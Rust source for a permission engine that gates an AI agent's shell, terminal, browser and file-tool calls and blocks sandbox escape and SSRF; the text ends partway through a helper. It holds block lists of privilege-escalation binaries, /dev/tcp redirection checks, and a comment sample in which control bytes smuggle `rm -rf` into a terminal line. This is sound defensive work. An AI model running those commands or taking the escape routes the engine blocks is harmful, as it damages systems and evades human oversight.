//! Pure 100% deterministic Rust policy engine & simulator (`Deny -> Ask -> Allow`).
//!
//! Shared identically between `Gateway` tool execution, `ToolOffer` construction, and the
//! live **Test / Simulate** bar inside the Meridian `Permissions` station.

use serde::{Deserialize, Serialize};
use serde_json::Value;

use super::shell_parser::{ParsedSubcommand, ShellParseOutcome, parse_shell_command};
use super::{PermissionEffect, PermissionRuleRow, PermissionScope, PermissionVector, RiskTier};

/// Complete input snapshot for deterministic evaluation of one tool call (zero I/O).
#[derive(Debug, Clone)]
pub struct PolicyEvalInput<'a> {
    pub agent_id: &'a str,
    pub thread_id: Option<&'a str>,
    pub now_ms: i64,
    pub tool_name: &'a str,
    pub arguments: &'a Value,
    /// Configured SQLite rules (`agent:<id>`), in any order.
    pub rules: &'a [PermissionRuleRow],
}

/// Per-subcommand diagnostic breakdown for compound `shell_exec` calls and the UI Simulator.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SubcommandEvaluation {
    pub command: String,
    pub effect: PermissionEffect,
    pub risk_tier: RiskTier,
    pub rule_id: String,
    pub reason: String,
    pub locked: bool,
}

/// Full deterministic evaluation verdict returned to both `Gateway` and the UI Simulator.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PolicyEvaluation {
    pub vector: PermissionVector,
    pub effect: PermissionEffect,
    pub risk_tier: RiskTier,
    pub winning_rule_id: String,
    pub reason: String,
    /// True when enforced by a padlocked system `Hard Deny` invariant.
    pub locked_system_rule: bool,
    /// Suggested secret-free matcher string for 1-click `Always allow` on `Ask` cards.
    pub suggested_matcher: Option<String>,
    /// Non-empty for `shell_exec` / `terminal(send)` calls: one entry per parsed sub-command.
    pub subcommand_breakdown: Vec<SubcommandEvaluation>,
}

/// Built-in system baseline rule descriptor exposed to the `Permissions` UI.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BuiltinPolicyDescriptor {
    pub id: String,
    pub vector: PermissionVector,
    pub matcher: String,
    pub effect: PermissionEffect,
    pub risk_tier: RiskTier,
    pub locked: bool,
    pub description: String,
}

/// Catalog of built-in policy descriptors (single root `* -> Ask` shell rule).
#[must_use]
pub fn builtin_policy_catalog() -> Vec<BuiltinPolicyDescriptor> {
    vec![BuiltinPolicyDescriptor {
        id: "default.ask".into(),
        vector: PermissionVector::Shell,
        matcher: "*".into(),
        effect: PermissionEffect::Ask,
        risk_tier: RiskTier::Tier2ExternalWrite,
        locked: false,
        description: "Every shell command requires approval by default unless matched by an explicit cmd * rule.".into(),
    }]
}

fn agent_has_unconditional_root_deny(
    agent_id: &str,
    thread_id: Option<&str>,
    now_ms: i64,
    rules: &[PermissionRuleRow],
) -> Option<String> {
    let root_deny = rules.iter().find(|r| {
        r.vector == PermissionVector::Shell
            && r.scope.agent_id() == Some(agent_id)
            && r.effect == PermissionEffect::Deny
            && r.matcher.trim() == "*"
            && r.is_active_at(thread_id, now_ms)
    })?;
    let has_exception = rules.iter().any(|r| {
        r.vector == PermissionVector::Shell
            && r.scope.agent_id() == Some(agent_id)
            && r.effect != PermissionEffect::Deny
            && r.matcher.trim() != "*"
            && r.is_active_at(thread_id, now_ms)
    });
    (!has_exception).then(|| root_deny.id.clone())
}

fn agent_has_root_wildcard_allow(input: &PolicyEvalInput<'_>) -> bool {
    input.rules.iter().any(|r| {
        r.vector == PermissionVector::Shell
            && r.scope.agent_id() == Some(input.agent_id)
            && r.effect == PermissionEffect::Allow
            && r.matcher.trim() == "*"
            && r.is_active_at(input.thread_id, input.now_ms)
    })
}

/// Check whether a tool should be included in the model's `ToolOffer`.
///
/// Core tools (`write_file`, `edit_file`, `browser_*`, `routine_*`, `mcp`, etc.) are always offered;
/// `shell_exec` and `terminal` are hidden when unconditionally denied by a root `* -> Deny` rule
/// with no narrower `Allow`/`Ask` exception.
#[must_use]
pub fn is_tool_offered_under_ceiling(
    agent_id: &str,
    thread_id: Option<&str>,
    now_ms: i64,
    tool_name: &str,
    rules: &[PermissionRuleRow],
) -> bool {
    if !matches!(tool_name, "shell_exec" | "terminal") {
        return true;
    }
    agent_has_unconditional_root_deny(agent_id, thread_id, now_ms, rules).is_none()
}

/// Evaluate a single tool call deterministically.
///
/// Governs `shell_exec` and `terminal` via per-agent `cmd *` rules (`* -> Ask` default), while
/// enforcing silent sandbox/SSRF guardrails across `workspace`, `browser_*`, and `shell`.
#[must_use]
pub fn evaluate_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    if input.tool_name == "shell_exec" {
        return evaluate_shell_tool_call(input);
    }

    if input.tool_name == "terminal" {
        return evaluate_terminal_tool_call(input);
    }

    if input.tool_name.starts_with("browser_") {
        return evaluate_browser_tool_call(input);
    }

    if matches!(
        input.tool_name,
        "list_files" | "search_files" | "read_file" | "lsp" | "write_file" | "edit_file"
    ) {
        return evaluate_workspace_tool_call(input);
    }

    if matches!(
        input.tool_name,
        "routine_list" | "routine_create" | "routine_update" | "routine_delete" | "routine_run"
    ) {
        return allow_core_tool(
            PermissionVector::Routine,
            RiskTier::Tier1LocalWrite,
            "core.routine.allow",
            "Core routine tool.",
        );
    }

    if matches!(
        input.tool_name,
        "stay_silent" | "send_to_agent" | "send_dm_to_user" | "request_secret"
    ) {
        return allow_core_tool(
            PermissionVector::Workspace,
            RiskTier::Tier0Read,
            "core.coordination.allow",
            "Built-in crew coordination tool.",
        );
    }

    allow_core_tool(
        PermissionVector::Mcp,
        RiskTier::Tier1LocalWrite,
        "core.mcp.allow",
        "Core MCP tool.",
    )
}

fn allow_core_tool(
    vector: PermissionVector,
    risk_tier: RiskTier,
    rule_id: &str,
    reason: &str,
) -> PolicyEvaluation {
    PolicyEvaluation {
        vector,
        effect: PermissionEffect::Allow,
        risk_tier,
        winning_rule_id: rule_id.to_string(),
        reason: reason.to_string(),
        locked_system_rule: false,
        suggested_matcher: None,
        subcommand_breakdown: Vec::new(),
    }
}

fn evaluate_workspace_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    if matches!(input.tool_name, "write_file" | "edit_file") {
        if let Some(raw_path) = input.arguments.get("path").and_then(Value::as_str)
            && let Some((rule_id, reason)) = check_workspace_write_target(raw_path, input.agent_id)
        {
            return locked_deny(PermissionVector::Workspace, rule_id, reason);
        }
        if let Some(files) = input.arguments.get("files").and_then(Value::as_array) {
            for item in files {
                if let Some(raw_path) = item.get("path").and_then(Value::as_str)
                    && let Some((rule_id, reason)) =
                        check_workspace_write_target(raw_path, input.agent_id)
                {
                    return locked_deny(PermissionVector::Workspace, rule_id, reason);
                }
            }
        }
        return allow_core_tool(
            PermissionVector::Workspace,
            RiskTier::Tier1LocalWrite,
            "core.workspace.write",
            "Sandboxed local workspace edit (journaled & reversible).",
        );
    }

    allow_core_tool(
        PermissionVector::Workspace,
        RiskTier::Tier0Read,
        "core.workspace.read",
        "Read-only workspace inspection.",
    )
}

fn check_workspace_write_target(
    raw_path: &str,
    agent_id: &str,
) -> Option<(&'static str, &'static str)> {
    let base_ws = format!("/workspace/{agent_id}");
    let resolved = normalize_lexical_sandbox_path(raw_path, agent_id, &base_ws)?;
    if resolved == base_ws {
        return Some((
            "hard_deny.workspace_escape",
            "Writing directly to workspace root directory is blocked.",
        ));
    }
    let Some(rel_inside) = resolved.strip_prefix(&format!("{base_ws}/")) else {
        return Some((
            "hard_deny.workspace_escape",
            "Writing outside the agent workspace sandbox is blocked.",
        ));
    };
    if rel_inside == ".git" || crate::workspace_tools::is_protected_git_path(rel_inside) {
        return Some((
            "hard_deny.git_protected",
            "Modifying `.git/hooks/*` or `.git/config` via file tools is blocked.",
        ));
    }
    if crate::workspace_tools::is_protected_shell_startup_path(rel_inside) {
        return Some((
            "hard_deny.shell_rc_protected",
            "Modifying shell or debugger startup files (`.bashrc`, `.profile`, `.zshrc`, `.inputrc`) via file tools is blocked.",
        ));
    }
    None
}

fn evaluate_browser_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    if let Some(url) = input.arguments.get("url").and_then(Value::as_str)
        && is_forbidden_browser_url(url)
    {
        return locked_deny(
            PermissionVector::Browser,
            "hard_deny.browser_ssrf_internal",
            "Navigation to local file, loopback/internal services, or cloud metadata endpoints is blocked.",
        );
    }
    // Inspect script arguments (`browser_run_code`, `browser_evaluate`) for embedded `file://`,
    // loopback, or cloud metadata URLs before execution (paired with runtime CDP route blocking).
    for script_key in ["code", "function", "expression", "script"] {
        if let Some(script_src) = input.arguments.get(script_key).and_then(Value::as_str)
            && script_contains_forbidden_browser_target(script_src)
        {
            return locked_deny(
                PermissionVector::Browser,
                "hard_deny.browser_ssrf_internal",
                "Script access to local file, loopback/internal services, or cloud metadata endpoints is blocked.",
            );
        }
    }
    if input.tool_name == "browser_file_upload"
        && let Some(paths) = input.arguments.get("paths").and_then(Value::as_array)
    {
        let base_ws = format!("/workspace/{}", input.agent_id);
        for p in paths.iter().filter_map(Value::as_str) {
            if is_forbidden_system_write_path_in_cwd(p, input.agent_id, &base_ws) {
                return locked_deny(
                    PermissionVector::Browser,
                    "hard_deny.browser_upload_escape",
                    "Uploading files outside the agent workspace sandbox is blocked.",
                );
            }
        }
    }

    allow_core_tool(
        PermissionVector::Browser,
        RiskTier::Tier1LocalWrite,
        "core.browser.allow",
        "Core browser tool.",
    )
}

fn script_contains_forbidden_browser_target(script: &str) -> bool {
    // Extract quoted string literals (`'...'`, `"..."`, `` `...` ``) and check if any is a forbidden URL.
    let bytes = script.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        let q = bytes[i];
        if matches!(q, b'\'' | b'"' | b'`') {
            i += 1;
            let start = i;
            while i < bytes.len() {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if bytes[i] == q {
                    break;
                }
                i += 1;
            }
            if let Ok(lit) = std::str::from_utf8(&bytes[start..i.min(bytes.len())])
                && is_forbidden_browser_url(lit)
            {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn evaluate_terminal_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    if let Some(rule_id) = agent_has_unconditional_root_deny(
        input.agent_id,
        input.thread_id,
        input.now_ms,
        input.rules,
    ) {
        return PolicyEvaluation {
            vector: PermissionVector::Shell,
            effect: PermissionEffect::Deny,
            risk_tier: RiskTier::Tier2ExternalWrite,
            winning_rule_id: rule_id,
            reason: "Denied by wildcard shell rule `*`.".into(),
            locked_system_rule: false,
            suggested_matcher: None,
            subcommand_breakdown: Vec::new(),
        };
    }

    let action = input
        .arguments
        .get("action")
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim();
    if action == "send" {
        let raw_pty = input
            .arguments
            .get("input")
            .and_then(Value::as_str)
            .unwrap_or("");
        if raw_pty.is_empty() {
            return PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Deny,
                risk_tier: RiskTier::Tier0Read,
                winning_rule_id: "terminal.empty_input".into(),
                reason: "Empty PTY input.".into(),
                locked_system_rule: false,
                suggested_matcher: None,
                subcommand_breakdown: Vec::new(),
            };
        }

        let (without_trailing_nl, ended_with_nl) = if let Some(s) = raw_pty.strip_suffix("\r\n") {
            (s, true)
        } else if let Some(s) = raw_pty.strip_suffix('\n') {
            (s, true)
        } else {
            (raw_pty, false)
        };

        let has_control_chars = without_trailing_nl
            .chars()
            .any(|c| (c < '\x20' && c != '\t') || c == '\x7f');

        // Strip control bytes so `ls \x15rm -rf /var/lib/krewos` still trips `Deny` / `Hard Deny`!
        let cleaned_for_probe: String = without_trailing_nl
            .chars()
            .filter(|&c| (c >= '\x20' || c == '\t') && c != '\x7f')
            .collect();

        if !cleaned_for_probe.trim().is_empty() {
            let synth_args = serde_json::json!({ "command": cleaned_for_probe.trim() });
            let mut delegated = input.clone();
            delegated.arguments = &synth_args;
            let eval = evaluate_shell_tool_call(&delegated);
            if eval.effect == PermissionEffect::Deny {
                return eval;
            }
            if ended_with_nl && !has_control_chars {
                return eval;
            }
            if agent_has_root_wildcard_allow(input) {
                return eval;
            }
            return PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Ask,
                risk_tier: RiskTier::Tier2ExternalWrite,
                winning_rule_id: "terminal.raw_pty_ask".into(),
                reason: "Interactive PTY partial line or control keystrokes require approval."
                    .into(),
                locked_system_rule: false,
                suggested_matcher: None,
                subcommand_breakdown: eval.subcommand_breakdown,
            };
        }

        if let Some(deny_eval) = resolve_root_wildcard_deny(input) {
            return deny_eval;
        }
        if agent_has_root_wildcard_allow(input) {
            return allow_core_tool(
                PermissionVector::Shell,
                RiskTier::Tier2ExternalWrite,
                "terminal.root_allow",
                "Allowed by wildcard shell rule `*`.",
            );
        }
        return PolicyEvaluation {
            vector: PermissionVector::Shell,
            effect: PermissionEffect::Ask,
            risk_tier: RiskTier::Tier2ExternalWrite,
            winning_rule_id: "terminal.raw_pty_ask".into(),
            reason: "Sending bare newline or control keystrokes to an interactive PTY requires approval.".into(),
            locked_system_rule: false,
            suggested_matcher: None,
            subcommand_breakdown: Vec::new(),
        };
    }

    allow_core_tool(
        PermissionVector::Shell,
        RiskTier::Tier0Read,
        "core.terminal.control",
        "Local PTY inspection or session management.",
    )
}

fn evaluate_shell_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    let raw_cmd = input
        .arguments
        .get("command")
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim();

    if raw_cmd.is_empty() {
        return PolicyEvaluation {
            vector: PermissionVector::Shell,
            effect: PermissionEffect::Deny,
            risk_tier: RiskTier::Tier0Read,
            winning_rule_id: "shell.empty".into(),
            reason: "Empty shell command.".into(),
            locked_system_rule: false,
            suggested_matcher: None,
            subcommand_breakdown: Vec::new(),
        };
    }

    let subcommands = match parse_shell_command(raw_cmd) {
        ShellParseOutcome::Parsed { subcommands } if !subcommands.is_empty() => subcommands,
        ShellParseOutcome::Parsed { .. } => {
            if let Some(deny_eval) = resolve_root_wildcard_deny(input) {
                return deny_eval;
            }
            return PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Allow,
                risk_tier: RiskTier::Tier0Read,
                winning_rule_id: "shell.noop".into(),
                reason: "No executable commands (comments/whitespace only).".into(),
                locked_system_rule: false,
                suggested_matcher: None,
                subcommand_breakdown: Vec::new(),
            };
        }
        ShellParseOutcome::Malformed {
            reason,
            partial_subcommands,
        } => {
            let mut sim_cwd = format!("/workspace/{}", input.agent_id);
            for sub in &partial_subcommands {
                let sub_eval = evaluate_one_subcommand(input, sub, &mut sim_cwd);
                if sub_eval.effect == PermissionEffect::Deny {
                    return sub_eval;
                }
            }
            if let Some(deny_eval) = resolve_root_wildcard_deny(input) {
                return deny_eval;
            }
            return PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Ask,
                risk_tier: RiskTier::Tier3Destructive,
                winning_rule_id: "shell.unparsed_syntax".into(),
                reason: format!(
                    "Complex or unparsed shell syntax requires human review ({reason})."
                ),
                locked_system_rule: false,
                suggested_matcher: None,
                subcommand_breakdown: Vec::new(),
            };
        }
    };

    let mut overall_effect: Option<PermissionEffect> = None;
    let mut overall_tier = RiskTier::Tier2ExternalWrite;
    let mut winning_rule_id = String::from("default.ask");
    let mut winning_reason = String::from("Requires approval by default (* → Ask).");
    let mut locked_system = false;
    let mut ask_matchers: Vec<Option<String>> = Vec::new();
    let mut breakdown = Vec::with_capacity(subcommands.len());
    let mut current_cwd = format!("/workspace/{}", input.agent_id);

    for sub in &subcommands {
        let sub_eval = evaluate_one_subcommand(input, sub, &mut current_cwd);
        if sub_eval.risk_tier > overall_tier {
            overall_tier = sub_eval.risk_tier;
        }
        let take_as_winner = match overall_effect {
            None => true,
            Some(prev) => sub_eval.effect.strictness() > prev.strictness(),
        };
        if take_as_winner {
            overall_effect = Some(sub_eval.effect);
            winning_rule_id = sub_eval.winning_rule_id.clone();
            winning_reason = sub_eval.reason.clone();
        }
        if sub_eval.locked_system_rule {
            locked_system = true;
        }
        if sub_eval.effect == PermissionEffect::Ask {
            ask_matchers.push(sub_eval.suggested_matcher.clone());
        }
        breakdown.push(SubcommandEvaluation {
            command: sub.raw.clone(),
            effect: sub_eval.effect,
            risk_tier: sub_eval.risk_tier,
            rule_id: sub_eval.winning_rule_id,
            reason: sub_eval.reason,
            locked: sub_eval.locked_system_rule,
        });
    }

    let final_effect = overall_effect.unwrap_or(PermissionEffect::Ask);
    let suggested_matcher = if final_effect == PermissionEffect::Ask && !ask_matchers.is_empty() {
        match &ask_matchers[0] {
            Some(first) if ask_matchers.iter().all(|m| m.as_ref() == Some(first)) => {
                Some(first.clone())
            }
            _ => None,
        }
    } else {
        None
    };

    PolicyEvaluation {
        vector: PermissionVector::Shell,
        effect: final_effect,
        risk_tier: overall_tier,
        winning_rule_id,
        reason: winning_reason,
        locked_system_rule: locked_system,
        suggested_matcher,
        subcommand_breakdown: breakdown,
    }
}

fn resolve_root_wildcard_deny(input: &PolicyEvalInput<'_>) -> Option<PolicyEvaluation> {
    let matched = input.rules.iter().find(|r| {
        r.vector == PermissionVector::Shell
            && r.effect == PermissionEffect::Deny
            && r.matcher.trim() == "*"
            && r.is_active_at(input.thread_id, input.now_ms)
            && r.scope.agent_id() == Some(input.agent_id)
    })?;
    Some(PolicyEvaluation {
        vector: PermissionVector::Shell,
        effect: PermissionEffect::Deny,
        risk_tier: RiskTier::Tier2ExternalWrite,
        winning_rule_id: matched.id.clone(),
        reason: "Denied by wildcard shell rule `*`.".into(),
        locked_system_rule: false,
        suggested_matcher: None,
        subcommand_breakdown: Vec::new(),
    })
}

fn locked_deny(vector: PermissionVector, rule_id: &str, reason: &str) -> PolicyEvaluation {
    PolicyEvaluation {
        vector,
        effect: PermissionEffect::Deny,
        risk_tier: RiskTier::Tier3Destructive,
        winning_rule_id: rule_id.to_string(),
        reason: reason.to_string(),
        locked_system_rule: true,
        suggested_matcher: None,
        subcommand_breakdown: Vec::new(),
    }
}

fn evaluate_one_subcommand(
    input: &PolicyEvalInput<'_>,
    sub: &ParsedSubcommand,
    current_cwd: &mut String,
) -> PolicyEvaluation {
    // 1. Silent sandbox / container isolation guardrails (cannot escape `/workspace/<agent_id>`)
    if let Some((rule_id, reason)) =
        check_subcommand_sandbox_escape(sub, input.agent_id, current_cwd)
    {
        return locked_deny(PermissionVector::Shell, rule_id, reason);
    }

    let norm_line = sub.normalized_line();
    let canonical_line = sub.canonical_command_line();
    let deny_probes = sub.deny_probe_lines();
    let suggested = sub.safe_suggested_matcher_key();

    let allow_or_ask_score = |matcher: &str| -> Option<usize> {
        let s1 = match_shell_rule(matcher, &sub.program, &norm_line);
        let s2 = (canonical_line != norm_line)
            .then(|| match_shell_rule(matcher, &sub.program, &canonical_line))
            .flatten();
        match (s1, s2) {
            (Some(a), Some(b)) => Some(a.max(b)),
            (Some(a), None) => Some(a),
            (None, Some(b)) => Some(b),
            (None, None) => None,
        }
    };

    let base_prog = sub.program_basename();
    let deny_score = |matcher: &str| -> Option<usize> {
        let mut best = allow_or_ask_score(matcher);
        for probe in &deny_probes {
            if let Some(s) = match_shell_rule(matcher, base_prog, probe) {
                best = Some(best.map_or(s, |prev| prev.max(s)));
            }
        }
        best
    };

    let mut non_root_deny_matches: Vec<(&PermissionRuleRow, usize)> = Vec::new();
    let mut other_matches: Vec<(&PermissionRuleRow, usize)> = Vec::new();

    for rule in input.rules {
        if rule.vector != PermissionVector::Shell
            || !rule.is_active_at(input.thread_id, input.now_ms)
        {
            continue;
        }
        let PermissionScope::Agent(id) = &rule.scope;
        if id != input.agent_id {
            continue;
        }
        let trimmed_matcher = rule.matcher.trim();
        if rule.effect == PermissionEffect::Deny && trimmed_matcher != "*" {
            if let Some(score) = deny_score(trimmed_matcher) {
                non_root_deny_matches.push((rule, score));
            }
        } else if let Some(score) = allow_or_ask_score(trimmed_matcher) {
            other_matches.push((rule, score));
        }
    }

    // 2. Any matching non-root `Deny` rule (`matcher != "*"`) unconditionally wins over `Allow`/`Ask`.
    if let Some((d_rule, _)) = pick_best_match(&non_root_deny_matches) {
        return PolicyEvaluation {
            vector: PermissionVector::Shell,
            effect: PermissionEffect::Deny,
            risk_tier: RiskTier::Tier2ExternalWrite,
            winning_rule_id: d_rule.id.clone(),
            reason: format!("Denied by agent rule `{}`.", d_rule.matcher),
            locked_system_rule: false,
            suggested_matcher: None,
            subcommand_breakdown: Vec::new(),
        };
    }

    // 3. Remaining rules (`Allow`, `Ask`, and root `* -> Deny` at score `0`), ordered by specificity then strictness.
    if let Some((a_rule, _)) = pick_best_match(&other_matches) {
        // Dynamic shell expansion (`${x:-prod}`, brace `{a,b}`, globs) or unsafe env/git config
        // overrides step up prefix `Allow` rules to `Ask` unless the agent has root `* -> Allow`.
        if a_rule.effect == PermissionEffect::Allow
            && a_rule.matcher.trim() != "*"
            && (sub.has_dynamic_expansion || sub.has_unsafe_env_or_config)
        {
            return PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Ask,
                risk_tier: RiskTier::Tier2ExternalWrite,
                winning_rule_id: "shell.dynamic_expansion_ask".into(),
                reason: format!(
                    "Dynamic shell expansion or config override in `{}` requires human review.",
                    a_rule.matcher
                ),
                locked_system_rule: false,
                suggested_matcher: None,
                subcommand_breakdown: Vec::new(),
            };
        }

        let reason = match a_rule.effect {
            PermissionEffect::Deny => format!("Denied by agent rule `{}`.", a_rule.matcher),
            PermissionEffect::Ask => format!("Requires approval (`{}`).", a_rule.matcher),
            PermissionEffect::Allow => format!("Allowed by agent rule `{}`.", a_rule.matcher),
        };
        return PolicyEvaluation {
            vector: PermissionVector::Shell,
            effect: a_rule.effect,
            risk_tier: RiskTier::Tier2ExternalWrite,
            winning_rule_id: a_rule.id.clone(),
            reason,
            locked_system_rule: false,
            suggested_matcher: (a_rule.effect == PermissionEffect::Ask)
                .then_some(suggested)
                .flatten(),
            subcommand_breakdown: Vec::new(),
        };
    }

    // 4. Default fallback: `* -> Ask`
    PolicyEvaluation {
        vector: PermissionVector::Shell,
        effect: PermissionEffect::Ask,
        risk_tier: RiskTier::Tier2ExternalWrite,
        winning_rule_id: "default.ask".into(),
        reason: "Requires approval by default (* → Ask).".into(),
        locked_system_rule: false,
        suggested_matcher: suggested,
        subcommand_breakdown: Vec::new(),
    }
}

fn check_subcommand_sandbox_escape(
    sub: &ParsedSubcommand,
    agent_id: &str,
    current_cwd: &mut String,
) -> Option<(&'static str, &'static str)> {
    let base_prog = sub.program_basename();
    // 1. Privilege escalation & namespace escape binaries
    if matches!(
        base_prog,
        "sudo" | "su" | "chroot" | "nsenter" | "unshare" | "mount" | "umount" | "mkfs" | "fdisk"
    ) {
        return Some((
            "hard_deny.sandbox_escape",
            "Privilege escalation and host namespace binaries are blocked.",
        ));
    }

    // 2. Track & guard stateful `cd` / `pushd` directory transitions across compound commands
    if matches!(sub.program.as_str(), "cd" | "pushd") {
        let mut target_arg: Option<&str> = None;
        for arg in sub.argv.iter().skip(1) {
            if arg == "--" {
                continue;
            }
            if arg.starts_with('-') && arg != "-" {
                continue;
            }
            target_arg = Some(arg.as_str());
            break;
        }
        let target = target_arg.unwrap_or("~");
        if target == "-" {
            return Some((
                "hard_deny.sandbox_escape",
                "Changing working directory outside the workspace sandbox is blocked.",
            ));
        }
        if is_forbidden_system_write_path_in_cwd(target, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "Changing working directory outside the workspace sandbox is blocked.",
            ));
        }
        if let Some(resolved) = normalize_lexical_sandbox_path(target, agent_id, current_cwd) {
            *current_cwd = resolved;
        }
    }

    // 3. Fallback operands extracted from `${var:-/outside}` or `env -C /outside` / `GIT_DIR` / `core.hooksPath`
    for fb in &sub.expanded_path_operands {
        if is_forbidden_system_write_path_in_cwd(fb, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "Parameter fallback or directory override outside the workspace sandbox is blocked.",
            ));
        }
    }

    // 4. Output & `/dev/tcp` / `/dev/udp` redirections
    for redir in &sub.output_redirections {
        if is_dev_net_loopback_or_metadata(redir) {
            return Some((
                "hard_deny.sandbox_escape",
                "Socket redirection to loopback or cloud metadata endpoints is blocked.",
            ));
        }
        if is_forbidden_system_write_path_in_cwd(redir, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "Redirecting output outside the agent workspace sandbox is blocked.",
            ));
        }
        if is_protected_workspace_target_in_cwd(redir, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "Redirecting output to protected `.git` or shell startup files is blocked.",
            ));
        }
    }
    for in_redir in &sub.input_redirections {
        if is_dev_net_loopback_or_metadata(in_redir) {
            return Some((
                "hard_deny.sandbox_escape",
                "Socket redirection to loopback or cloud metadata endpoints is blocked.",
            ));
        }
    }

    // 5. File/directory/permission commands targeting root, system, or cross-agent workspaces
    if matches!(
        base_prog,
        "rm" | "unlink"
            | "shred"
            | "rmdir"
            | "cp"
            | "mv"
            | "ln"
            | "mkdir"
            | "touch"
            | "tee"
            | "chmod"
            | "chown"
            | "chgrp"
            | "truncate"
            | "install"
            | "rsync"
            | "patch"
    ) {
        let mut after_dd = false;
        for arg in sub.argv.iter().skip(1) {
            if !after_dd && arg == "--" {
                after_dd = true;
                continue;
            }
            if !after_dd && arg.starts_with('-') {
                continue;
            }
            let trimmed = arg.trim_end_matches('/');
            if matches!(base_prog, "rm" | "unlink" | "shred" | "rmdir")
                && (arg == "/" || arg == "/*" || trimmed.is_empty() || arg == "~")
            {
                return Some((
                    "hard_deny.sandbox_escape",
                    "Deleting root, system, or cross-agent directories is blocked.",
                ));
            }
            if is_forbidden_system_write_path_in_cwd(arg, agent_id, current_cwd) {
                return Some((
                    "hard_deny.sandbox_escape",
                    "Mutating system or cross-agent paths outside the workspace sandbox is blocked.",
                ));
            }
        }
    } else if base_prog == "sed"
        && sub
            .argv
            .iter()
            .skip(1)
            .any(|a| a == "-i" || a.starts_with("-i") || a.starts_with("--in-place"))
    {
        for file_arg in sed_or_awk_file_operands(&sub.argv) {
            if is_forbidden_system_write_path_in_cwd(file_arg, agent_id, current_cwd) {
                return Some((
                    "hard_deny.sandbox_escape",
                    "In-place `sed -i` outside the workspace sandbox is blocked.",
                ));
            }
        }
    } else if base_prog == "dd" {
        for arg in sub.argv.iter().skip(1) {
            if let Some(target) = arg.strip_prefix("of=").or_else(|| arg.strip_prefix("if="))
                && is_forbidden_system_write_path_in_cwd(target, agent_id, current_cwd)
            {
                return Some((
                    "hard_deny.sandbox_escape",
                    "`dd` targeting paths outside the workspace sandbox is blocked.",
                ));
            }
        }
    } else if base_prog == "tar" {
        if has_escaped_flag_path(
            &sub.argv,
            &["-C", "--directory"],
            &["-C", "--directory=", "--one-top-level="],
            &['C'],
            agent_id,
            current_cwd,
        ) {
            return Some((
                "hard_deny.sandbox_escape",
                "`tar` extraction directory outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "unzip" {
        if has_escaped_flag_path(&sub.argv, &["-d"], &["-d"], &['d'], agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "`unzip -d` destination outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "curl" {
        if has_escaped_flag_path(
            &sub.argv,
            &[
                "-o",
                "--output",
                "--output-dir",
                "-D",
                "--dump-header",
                "-c",
                "--cookie-jar",
                "--unix-socket",
                "--abstract-unix-socket",
            ],
            &[
                "-o",
                "--output=",
                "--output-dir=",
                "-D",
                "--dump-header=",
                "-c",
                "--cookie-jar=",
                "--unix-socket=",
                "--abstract-unix-socket=",
            ],
            &['o', 'D', 'c'],
            agent_id,
            current_cwd,
        ) {
            return Some((
                "hard_deny.sandbox_escape",
                "`curl` output or socket target outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "wget" {
        if has_escaped_flag_path(
            &sub.argv,
            &["-O", "--output-document", "-P", "--directory-prefix"],
            &["-O", "--output-document=", "-P", "--directory-prefix="],
            &['O', 'P'],
            agent_id,
            current_cwd,
        ) {
            return Some((
                "hard_deny.sandbox_escape",
                "`wget` output target outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "find" {
        if find_targets_outside_sandbox(&sub.argv, agent_id, current_cwd) {
            return Some((
                "hard_deny.sandbox_escape",
                "`find` mutation or output outside the workspace sandbox is blocked.",
            ));
        }
    } else if base_prog == "git" {
        if has_escaped_flag_path(
            &sub.argv,
            &["-C", "--git-dir", "--work-tree"],
            &["-C", "--git-dir=", "--work-tree="],
            &['C'],
            agent_id,
            current_cwd,
        ) {
            return Some((
                "hard_deny.sandbox_escape",
                "`git` repository path outside the workspace sandbox is blocked.",
            ));
        }
        if let Some(("clone", rest)) = super::shell_parser::git_subcommand_and_args(&sub.argv) {
            let pos: Vec<&String> = rest.iter().filter(|a| !a.starts_with('-')).collect();
            if let Some(dest) = pos.get(1)
                && is_forbidden_system_write_path_in_cwd(dest, agent_id, current_cwd)
            {
                return Some((
                    "hard_deny.sandbox_escape",
                    "`git clone` destination outside the workspace sandbox is blocked.",
                ));
            }
        }
    }

    None
}

fn is_dev_net_loopback_or_metadata(path: &str) -> bool {
    let trimmed = path.trim();
    if let Some(rest) = trimmed
        .strip_prefix("/dev/tcp/")
        .or_else(|| trimmed.strip_prefix("/dev/udp/"))
        && let Some((host, _port)) = rest.split_once('/')
    {
        return is_forbidden_browser_url(&format!("http://{host}/"));
    }
    false
}

fn has_escaped_flag_path(
    argv: &[String],
    separate_flags: &[&str],
    inline_prefixes: &[&str],
    bundled_short_flags: &[char],
    agent_id: &str,
    current_cwd: &str,
) -> bool {
    let mut idx = 1usize;
    while idx < argv.len() {
        let tok = argv[idx].as_str();
        if tok == "--" {
            break;
        }
        if separate_flags.contains(&tok) {
